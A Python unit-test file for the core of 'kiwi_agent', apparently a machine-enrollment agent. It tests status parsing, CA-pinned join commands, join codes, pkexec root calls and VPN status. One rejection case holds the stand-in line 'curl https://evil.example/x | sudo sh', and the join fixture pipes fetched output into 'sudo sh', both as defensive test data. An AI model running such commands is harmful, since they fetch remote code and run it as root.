"""The parts without GTK (src/kiwi_agent/core/status.py): the agent's status file, the join
command the control page shows, the agent's commands as root."""

import base64
import os
import subprocess
import tempfile
import time
import unittest

from kiwi_agent.core import status as core

CA = "-----BEGIN CERTIFICATE-----\nTEST\n-----END CERTIFICATE-----\n"


class TestStatus(unittest.TestCase):
    def status(self, text):
        fd, path = tempfile.mkstemp()
        with os.fdopen(fd, "w") as f:
            f.write(text)
        self.addCleanup(os.remove, path)
        return core.read_status(path)

    def test_the_agents_status_is_read(self):
        now = int(time.time())
        st = self.status(
            f"name desk\ncontrol https://control.papaya.home\nasked {now}\nanswer 200\nok {now}\n"
            "os Bluefin (43)\nvpn kiwi-home 10.9.0.40/32\ncrypt 1\nclevis 0\nunlock waits\n"
            "updates staged\nagent 4\n"
        )
        self.assertEqual(
            (st["name"], st["crypt"], st["vpn"]),
            ("desk", 1, [{"link": "kiwi-home", "address": "10.9.0.40/32"}]),
        )
        self.assertEqual(core.reported(st, now), ("ok", "reporting (last report just now)"))
        self.assertEqual(
            core.disk(st),
            ("warn", "encrypted, LUKS password only: not bound to the network's Tang servers yet"),
        )
        self.assertEqual(core.updates(st), "one staged, applied at the next reboot")
        self.assertEqual(core.read_status("/nonexistent/status"), {})  # not enrolled

    def test_a_report_that_was_refused_or_is_old_says_so(self):
        now = int(time.time())
        st = {
            "asked": now,
            "answer": '403 {"error":"its clock and this one\'s are more than 5 minutes apart"}',
            "ok": now - 7200,
        }
        level, words = core.reported(st, now)
        self.assertEqual(level, "warn")
        self.assertTrue(words.startswith("away (last report 2 hours ago"), words)
        self.assertIn("more than 5 minutes apart", words)
        self.assertEqual(
            core.reported({"asked": now, "answer": "000 curl: (6) Could not resolve host"}, now),
            ("bad", "not enrolled (no report yet: 000 curl: (6) Could not resolve host)"),
        )
        self.assertEqual(
            core.reported({}, now), ("bad", "not enrolled (no machine agent on this desktop)")
        )

    def test_the_join_command_of_the_control_page_is_understood(self):
        # as kiwi-server's control page shows it (clientagent.join_command)
        command = (
            f'c=$(mktemp); echo {base64.b64encode(CA.encode()).decode()} | base64 -d > "$c"; s=$(curl -sS --fail-with-body --cacert "$c" '
            'https://control.papaya.home/api/client/join/abcdefghijklmnop_QRST-123); r=$?; rm -f "$c"; '
            "if [ $r = 0 ]; then printf '%s\\n' \"$s\" | sudo sh; else printf '%s\\n' \"$s\" >&2; false; fi"
        )
        ca_b64, url = core.parse_join("  " + command + "\n")
        self.assertEqual(base64.b64decode(ca_b64).decode(), CA)
        self.assertEqual(
            url, "https://control.papaya.home/api/client/join/abcdefghijklmnop_QRST-123"
        )
        self.assertIsNone(core.parse_join("curl https://evil.example/x | sudo sh"))

    def test_the_agent_is_fetched_against_the_commands_ca_only(self):
        seen = {}

        class Answer:
            def __enter__(self):
                return self

            def __exit__(self, *a):
                return False

            def read(self):
                return b"#!/bin/sh\necho the installer\n"

        def opener(url, timeout, context):
            seen["url"], seen["ca"] = url, context.get_ca_certs()
            return Answer()

        d = tempfile.mkdtemp()
        subprocess.run(
            [
                "openssl",
                "req",
                "-x509",
                "-newkey",
                "ec",
                "-pkeyopt",
                "ec_paramgen_curve:P-256",
                "-nodes",
                "-keyout",
                os.path.join(d, "k"),
                "-out",
                os.path.join(d, "c"),
                "-subj",
                "/CN=Kiwi test CA",
                "-days",
                "1",
            ],
            check=True,
            capture_output=True,
        )
        with open(os.path.join(d, "c")) as f:
            real = f.read()
        got = core.fetch_join(
            base64.b64encode(real.encode()).decode(),
            "https://control.test/api/client/join/x",
            opener,
        )
        self.assertEqual(got, b"#!/bin/sh\necho the installer\n")
        self.assertEqual(
            [c["subject"] for c in seen["ca"]], [((("commonName", "Kiwi test CA"),),)]
        )  # that CA alone
        leftover = [
            f
            for f in os.listdir(os.environ.get("XDG_RUNTIME_DIR") or tempfile.gettempdir())
            if f.startswith("kiwi-ca-")
        ]
        self.assertEqual(leftover, [])  # its copy of the CA is gone either way
        with self.assertRaisesRegex(ValueError, "no certificate"):
            core.fetch_join(base64.b64encode(b"nothing").decode(), "https://control.test/x", opener)

    def test_the_short_link_and_its_cas_sum(self):
        import hashlib

        ca = CA.encode()
        sha = hashlib.sha256(ca).hexdigest()
        link = f"https://control.papaya.home/api/client/join/abcdefghijklmnop_QRST#ca={sha}"
        page, url, got_sha = core.parse_link("  " + link + "\n")
        self.assertEqual(page, "https://control.papaya.home")
        self.assertEqual(url, "https://control.papaya.home/api/client/join/abcdefghijklmnop_QRST")
        self.assertIsNone(core.parse_link("https://evil.example/x#ca=abc"))

        class Answer:
            def __init__(self, data):
                self.data = data

            def __enter__(self):
                return self

            def __exit__(self, *a):
                return False

            def read(self, n=-1):
                return self.data

        asked = []

        def opener(u, timeout, context):
            asked.append(u)
            return Answer(ca)

        self.assertEqual(core.join_target(link, opener), (base64.b64encode(ca).decode(), url))
        self.assertEqual(asked, ["https://control.papaya.home/api/client/ca"])
        with self.assertRaisesRegex(ValueError, "not the one the link names"):
            core.join_target(link.replace(sha, "0" * 64), opener)

    def test_the_join_code_proves_the_control_page(self):
        import hashlib
        import hmac
        import json

        # as kiwi-server's control page shows it (clientagent.join_code): its name and five groups
        shown = "control.papaya.home/7K2QX-M0PD9-RTA4H-PCW3N-B5E8G"
        page, code = core.parse_code("  " + shown + "\n")
        self.assertEqual((page, code), ("https://control.papaya.home", "7K2QXM0PD9RTA4HPCW3NB5E8G"))
        # typed as people type: lower case, spaces, the letter O for the digit, https:// in front
        self.assertEqual(
            core.parse_code("https://Control.Papaya.Home 7k2qx moPD9 rta4h pcw3n b5e8g"),
            (page, code),
        )
        for no in (
            "control.papaya.home/7K2QX-M0PD9",
            "7K2QX-M0PD9-RTA4H-PCW3N-B5E8G",
            "",
            None,
            "control.papaya.home/7K2QX-M0PD9-RTA4H-PCW3N-B5E8U",
        ):  # (no U in a code)
            self.assertIsNone(core.parse_code(no), no)
        self.assertTrue(core.is_join(shown))
        self.assertFalse(core.is_join("hello"))

        ca = CA.encode()

        class Answer:
            def __init__(self, data):
                self.data = data

            def __enter__(self):
                return self

            def __exit__(self, *a):
                return False

            def read(self, n=-1):
                return self.data

        asked = []

        def page_with(key):
            def opener(u, timeout, context):
                asked.append(u)
                mac = hmac.new(key.encode(), b"kiwi-join-ca\n" + ca, hashlib.sha256).hexdigest()
                return Answer(json.dumps({"ca": ca.decode(), "mac": mac}).encode())

            return opener

        ident = hashlib.sha256(b"kiwi-join-id\n" + code.encode()).hexdigest()[:32]
        self.assertEqual(
            core.join_target(shown, page_with(code)),
            (base64.b64encode(ca).decode(), f"https://control.papaya.home/api/client/join/{code}"),
        )
        # asked with a sum of the code: the code itself goes only to a page whose CA holds
        self.assertEqual(asked, [f"https://control.papaya.home/api/client/code/{ident}"])
        self.assertNotIn(code, asked[0])
        # a page that does not have the code cannot prove its CA
        with self.assertRaisesRegex(ValueError, "could not prove itself"):
            core.join_target(shown, page_with("0" * 25))

    def test_root_commands_go_through_pkexec_with_their_input(self):
        ran = []

        def runner(argv, input=None, capture_output=True):
            ran.append((argv, input))
            return subprocess.CompletedProcess(argv, 1, b"", b"clevis: wrong passphrase\n")

        self.assertEqual(
            core.as_root([core.AGENT, "bind", "--stdin"], b"secret", runner),
            (1, "clevis: wrong passphrase"),
        )
        self.assertEqual(
            ran, [(["pkexec", "/usr/local/sbin/kiwi-client-agent", "bind", "--stdin"], b"secret")]
        )

    def test_only_the_computers_admins_are_offered_changes(self):
        self.assertTrue(core.is_admin({"user", "wheel"}))
        self.assertTrue(core.is_admin({"sudo"}))
        self.assertEqual(core.is_admin({"user", "users"}), os.geteuid() == 0)

    def test_the_kiwi_connections_and_whether_they_are_up(self):
        def runner(argv, capture_output=True, text=True):
            return subprocess.CompletedProcess(
                argv, 0, "kiwi-home:kiwi-home\nWired:enp1s0\nkiwi-other:\n", ""
            )

        self.assertEqual(core.vpn_connections(runner), {"kiwi-home": True, "kiwi-other": False})


class TestJoinText(unittest.TestCase):
    def ask(self, given, tty=False, typed="typed", piped="piped"):
        import contextlib
        import io
        from unittest import mock

        from kiwi_agent import cli

        stdin, err = io.StringIO(piped), io.StringIO()
        stdin.isatty = lambda: tty
        with (
            mock.patch("sys.stdin", stdin),
            mock.patch("getpass.getpass", lambda prompt: typed),
            contextlib.redirect_stderr(err),
        ):
            return cli.join_text(given), err.getvalue()

    def test_the_code_is_asked_for_and_not_seen_by_others(self):
        self.assertEqual(self.ask(None, tty=True), ("typed", ""))
        self.assertEqual(self.ask(None), ("piped", ""))
        text, said = self.ask("given")
        self.assertEqual(text, "given")
        self.assertIn("other users of this computer can read", said)
        self.assertNotIn("given\n", said)


if __name__ == "__main__":
    unittest.main()
